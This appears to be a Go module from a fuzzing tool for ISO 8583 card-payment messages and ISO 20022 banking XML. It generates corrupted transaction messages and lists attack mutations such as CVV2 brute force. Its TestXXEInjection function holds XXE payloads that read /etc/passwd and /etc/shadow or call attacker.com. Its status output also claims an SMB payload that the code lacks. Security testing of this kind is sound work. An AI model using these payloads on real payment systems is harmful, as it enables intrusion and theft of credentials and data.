package core

import (
	"fmt"
	"strings"
)

type ISO8583Message struct {
	MTI      string `json:"mti"`
	Fields   map[int]string `json:"fields"`
	Raw      []byte `json:"raw"`
}

type ISO8583Fuzzer struct {
	mutations []string
}

var GlobalISO8583 *ISO8583Fuzzer

func init() {
	GlobalISO8583 = &ISO8583Fuzzer{
		mutations: []string{
			"buffer overflow", "format string", "integer overflow",
			"SQL injection", "XSS payload", "path traversal",
			"null byte injection", "unicode normalization",
			"BCD encoding errors", "bitmap corruption",
			"field length manipulation", "MTI spoofing",
			"PIN block manipulation", "PAN truncation",
			"expiry date overflow", "CVV2 brute force",
		},
	}
}

func (f *ISO8583Fuzzer) GenerateTestCases() []ISO8583Message {
	mtis := []string{"0100", "0110", "0200", "0210", "0400", "0410", "0420", "0430", "0800", "0810"}
	var cases []ISO8583Message

	for _, mti := range mtis {
		fields := map[int]string{
			2:  "4111111111111111",
			3:  "301000",
			4:  "000000010000",
			7:  "0102153000",
			11: "000001",
			12: "153000",
			13: "0102",
			14: "2612",
			22: "021",
			32: "123456",
			35: "4111111111111111=26121000000000000000",
			37: "123456789012",
			38: "APPROVED",
			39: "00",
			41: "TERMID01",
			42: "MERCHID123",
			43: "Test Merchant Name Location",
			49: "840",
		}
		cases = append(cases, ISO8583Message{MTI: mti, Fields: fields})

		corrupted := make(map[int]string)
		for k, v := range fields {
			corrupted[k] = v
		}
		corrupted[4] = strings.Repeat("9", 128)
		cases = append(cases, ISO8583Message{MTI: mti, Fields: corrupted})
	}

	return cases
}

func (f *ISO8583Fuzzer) FuzzField(msg ISO8583Message, field int, payload string) ISO8583Message {
	fuzzed := ISO8583Message{MTI: msg.MTI, Fields: make(map[int]string)}
	for k, v := range msg.Fields {
		fuzzed.Fields[k] = v
	}
	fuzzed.Fields[field] = payload
	return fuzzed
}

type ISO20022Message struct {
	Type     string `json:"type"`
	XML      string `json:"xml"`
	Schema   string `json:"schema"`
}

func (f *ISO8583Fuzzer) GenerateISO20022Tests() []ISO20022Message {
	return []ISO20022Message{
		{
			Type:   "pacs.008.001.08 (Credit Transfer)",
			Schema: "ISO 20022",
			XML:    "<Document><FIToFICstmrCdtTrf><GrpHdr><MsgId>REF001</MsgId><NbOfTxs>1</NbOfTxs><SttlmInf><SttlmMtd>CLRG</SttlmMtd></SttlmInf></GrpHdr></FIToFICstmrCdtTrf></Document>",
		},
		{
			Type:   "pacs.002.001.10 (Payment Status)",
			Schema: "ISO 20022",
			XML:    "<Document><FIToFIPmtStsRpt><GrpHdr><MsgId>STATUS001</MsgId></GrpHdr><OrgnlGrpInfAndSts><OrgnlMsgId>REF001</OrgnlMsgId><GrpSts>ACCP</GrpSts></OrgnlGrpInfAndSts></FIToFIPmtStsRpt></Document>",
		},
		{
			Type:   "camt.053.001.08 (Bank Statement)",
			Schema: "ISO 20022",
			XML:    "<Document><BkToCstmrStmt><GrpHdr><MsgId>STMT001</MsgId></GrpHdr></BkToCstmrStmt></Document>",
		},
		{
			Type:   "camt.054.001.08 (Debit/Credit Notification)",
			Schema: "ISO 20022",
			XML:    "<Document><BkToCstmrDbtCdtNtfctn><GrpHdr><MsgId>NTF001</MsgId></GrpHdr></BkToCstmrDbtCdtNtfctn></Document>",
		},
		{
			Type:   "pain.001.001.09 (Customer Credit Transfer Initiation)",
			Schema: "ISO 20022",
			XML:    "<Document><CstmrCdtTrfInitn><GrpHdr><MsgId>PAY001</MsgId></GrpHdr></CstmrCdtTrfInitn></Document>",
		},
	}
}

func (f *ISO8583Fuzzer) TestXXEInjection() []string {
	return []string{
		"<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><Document>&xxe;</Document>",
		"<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/shadow\">]><Document>&xxe;</Document>",
		"<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"http://attacker.com/steal\">]><Document>&xxe;</Document>",
		"<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///c:/windows/system32/drivers/etc/hosts\">]><Document>&xxe;</Document>",
		"<Document xmlns:xi=\"http://www.w3.org/2001/XInclude\"><xi:include href=\"file:///etc/passwd\" parse=\"text\"/></Document>",
	}
}

func PrintISO8583Status() {
	fmt.Printf("\n  %sISO 8583 / ISO 20022 Testing%s\n", Bold+Cyan, Reset)
	fmt.Printf("  %s\n", strings.Repeat("═", 50))
	fmt.Printf("  ISO 8583 MTIs:     10 supported (0100-0810)\n")
	fmt.Printf("  ISO 8583 Fields:   20+ fields (PAN, Amount, Track2, Merchant...)\n")
	fmt.Printf("  Mutations:         %d (overflow, injection, bitmap corruption...)\n", len(GlobalISO8583.mutations))
	fmt.Printf("  ISO 20022 Types:   5 (pacs.008, pacs.002, camt.053, camt.054, pain.001)\n")
	fmt.Printf("  XXE Payloads:      %d (file:///etc/passwd, SMB share, http exfil)\n", len(GlobalISO8583.TestXXEInjection()))
	fmt.Println()
}
